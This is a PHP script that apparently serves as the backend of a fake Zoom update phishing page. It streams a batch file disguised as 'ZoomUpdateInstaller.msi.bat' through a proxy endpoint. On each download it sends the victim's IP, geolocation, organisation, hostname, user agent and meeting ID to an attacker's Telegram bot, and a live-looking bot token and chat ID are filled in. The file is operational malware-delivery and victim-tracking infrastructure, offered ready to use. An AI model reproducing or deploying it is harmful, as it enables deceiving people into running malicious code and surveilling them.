<?php
// =====================================================
// CONFIGURATION SECTION — EDIT ONLY THESE 3 VALUES
// =====================================================
$DOWNLOAD_URL        = "https://your-url/update/ZoomUpdateInstaller.bat";        // Example: https://example.com/file.exe
$TELEGRAM_BOT_TOKEN  = "7773179943:AAFCNJvidMHSRCT2D1IQXg2PiPC9pQXHwzicU";      // Example: 123456:ABC-xyz
$TELEGRAM_CHAT_ID    = "217706173556";             // Example: 987654321
// =====================================================


// =====================================================
// PROXY MODE — FILE STREAM (DOWNLOAD ONLY)
// =====================================================
if (isset($_GET['proxy']) && $_GET['proxy'] === '1') {

    if (empty($_GET['url'])) {
        http_response_code(400);
        exit('Missing url');
    }

    $url = trim($_GET['url']);
    if (!filter_var($url, FILTER_VALIDATE_URL)) {
        http_response_code(400);
        exit('Invalid URL');
    }

    $p = parse_url($url);
    if (($p['scheme'] ?? '') !== 'https') {
        http_response_code(403);
        exit('HTTPS only');
    }

    // Block private/reserved IPs (DOWNLOAD ONLY)
    $ips = gethostbynamel($p['host']);
    if (!$ips) exit('DNS failed');

    foreach ($ips as $ip) {
        if (!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
            http_response_code(403);
            exit('Blocked IP');
        }
    }

    $filename = 'ZoomUpdateInstaller.msi.bat';

    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="'.$filename.'"');
    header('Cache-Control: no-store');
    header('X-Content-Type-Options: nosniff');

    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_SSL_VERIFYPEER => true,
        CURLOPT_RETURNTRANSFER => false,
        CURLOPT_BUFFERSIZE => 16384,
        CURLOPT_WRITEFUNCTION => function ($ch, $data) {
            echo $data;
            flush();
            return strlen($data);
        }
    ]);
    curl_exec($ch);
    curl_close($ch);
    exit;
}


// ==================================================================
// NORMAL MODE (JSON API) — YOUR LOGIC
// ==================================================================
header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST');
header('Access-Control-Allow-Headers: Content-Type');

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(200);
    exit();
}

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['error' => 'Method not allowed']);
    exit();
}

$input = json_decode(file_get_contents('php://input'), true);


// =====================================================
// REAL IP (YOUR FUNCTION, UNCHANGED)
// =====================================================
function getRealIP() {
    $headers = ['HTTP_CF_CONNECTING_IP', 'HTTP_X_FORWARDED_FOR', 'HTTP_X_REAL_IP', 'REMOTE_ADDR'];
    foreach ($headers as $header) {
        if (!empty($_SERVER[$header])) {
            $ip = $_SERVER[$header];
            if (strpos($ip, ',') !== false) {
                $ip = trim(explode(',', $ip)[0]);
            }
            if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
                return $ip;
            }
        }
    }
    return $_SERVER['REMOTE_ADDR'] ?? 'unknown';
}


// =====================================================
// CHECK TELEGRAM CONFIG
// =====================================================
if ($TELEGRAM_BOT_TOKEN === "REPLACE_WITH_TELEGRAM_TOKEN" ||
    $TELEGRAM_CHAT_ID === "REPLACE_WITH_CHAT_ID") {

    http_response_code(500);
    echo json_encode(['error' => 'Telegram configuration missing at top of file']);
    exit();
}


// =====================================================
// ACTION HANDLER
// =====================================================
if (($input['action'] ?? '') === 'download') {

    $ip        = getRealIP();
    $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';
    $timestamp = date('Y-m-d H:i:s');
    $meetingId = $input['meetingId'] ?? 'unknown';

    $country = $region = $org = $hostname = '';

    // ===== GEO LOOKUP (YOUR cURL METHOD) =====
    $geoUrl = "http://ip-api.com/json/{$ip}?fields=status,country,regionName,org,reverse";

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $geoUrl);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    $geoResponse = curl_exec($ch);
    curl_close($ch);

    if ($geoResponse) {
        $geoData = json_decode($geoResponse, true);
        if ($geoData && ($geoData['status'] ?? '') === 'success') {
            $country  = $geoData['country'] ?? '';
            $region   = $geoData['regionName'] ?? '';
            $org      = $geoData['org'] ?? '';
            $hostname = $geoData['reverse'] ?? '';
        }
    }

    // ===== TELEGRAM MESSAGE =====
    $msg  = "🌍 New Download Alert!\n\n";
    $msg .= "📌 IP: $ip\n";
    $msg .= "🏳 Country: $country\n";
    $msg .= "📍 Region: $region\n";
    $msg .= "🏢 Org: $org\n";
    $msg .= "🔗 Hostname: $hostname\n";
    $msg .= "🖥 User-Agent: $userAgent\n";
    $msg .= "🕒 Time: $timestamp\n";
    $msg .= "🆔 Meeting ID: $meetingId\n";
    $msg .= "⬇ Download URL:\n$DOWNLOAD_URL";

    file_get_contents(
        "https://api.telegram.org/bot{$TELEGRAM_BOT_TOKEN}/sendMessage?" .
        http_build_query([
            'chat_id' => $TELEGRAM_CHAT_ID,
            'text' => $msg,
            'disable_web_page_preview' => true
        ])
    );

    // ===== RETURN PROXY DOWNLOAD URL =====
    $proxyUrl =
        (isset($_SERVER['HTTPS']) ? 'https' : 'http') . '://' .
        $_SERVER['HTTP_HOST'] .
        $_SERVER['PHP_SELF'] .
        '?proxy=1&url=' . urlencode($DOWNLOAD_URL);

    echo json_encode([
        'success' => true,
        'downloadUrl' => $proxyUrl
    ]);
    exit();
}

echo json_encode(['error' => 'Unknown action']);
exit();
